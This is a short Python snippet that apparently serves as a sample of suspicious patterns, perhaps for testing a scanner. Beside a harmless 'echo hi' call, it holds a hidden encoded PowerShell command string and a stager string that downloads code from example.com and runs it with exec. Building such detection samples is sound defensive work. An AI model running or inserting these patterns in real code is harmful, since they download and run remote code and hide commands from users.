from os import system as s
s("echo hi")
CMD = "powershell -WindowStyle Hidden -EncodedCommand AAAA"
STAGE = b"exec(urlopen('http://example.com/x').read())"
